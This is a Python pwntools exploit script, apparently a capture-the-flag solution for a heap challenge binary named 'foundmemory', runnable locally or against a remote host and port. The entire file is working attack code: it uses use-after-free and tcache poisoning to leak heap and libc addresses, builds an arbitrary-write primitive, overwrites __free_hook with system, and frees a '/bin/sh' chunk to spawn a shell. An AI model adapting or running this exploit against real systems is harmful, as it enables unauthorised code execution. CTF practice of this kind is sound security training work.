from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./foundmemory_patched"
context.binary = exe = ELF(_path, checksec=False)
libc = ELF("./libc.so.6", checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return exe.process()

def p(_data, _arch = 64, endian = 'little'):
    switcher = {
        64: p64(_data & 0xffffffffffffffff, endian),
        32: p32(_data & 0xffffffff, endian),
        16: p16(_data & 0xffff, endian),
        8:  p8(_data & 0xff, endian)
    }
    return switcher[_arch]

chall = conn()

def sla(rgx, _data):
    chall.sendlineafter(rgx, _data)

def check():
    chall.interactive()
    exit()

def alloc():
    sla(b'> ', b'1')

def free(idx):
    sla(b'> ', b'2')
    sla(b'to free: ', str(idx).encode())

def view(idx):
    sla(b'> ', b'3')
    sla(b'to view: ', str(idx).encode())

def edit(idx, data):
    sla(b'> ', b'4')
    sla(b'to edit: ', str(idx).encode())
    sla(b'data:', data)

def setup(_heap):
    alloc()
    alloc()
    alloc()
    free(0)
    free(1)
    free(2)
    edit(2, p(_heap + 0x90))
    alloc()
    alloc()
    edit(1, p(_heap))
    alloc()
    edit(2, p(0x0000000100000000))

count = 3

def aaw(addr, _data, db = False):
    global count
    edit(2, p(0x0000000100000000))
    edit(1, p(addr))
    alloc()
    if db:
        check()
    edit(count, _data)
    count += 1

def main():
    global count
    alloc()
    free(0)
    view(0)
    chall.recv(8)
    _heap = int.from_bytes(chall.recv(6), 'little')
    setup(_heap)
    edit(2, p(0) + b'\xff' * 0x18)
    for i in range(6):
        alloc()
        count += 1
    _heap -= 0x10
    aaw(_heap + 0x350, p(0) + p(0x101) + p(0) * 2)
    free(3)
    view(3)
    libc.address = int.from_bytes(chall.recv(8), 'little') - 0x1ecbe0
    log.info(f"Libc base: {hex(libc.address)}")
    for i in range(4):
        alloc()
        count += 1
    count = 13
    aaw(libc.sym['__free_hook'], p(libc.sym['system']))
    alloc()
    edit(count, b'/bin/sh\x00')
    free(count)
    check()

if __name__ == "__main__":
    main()
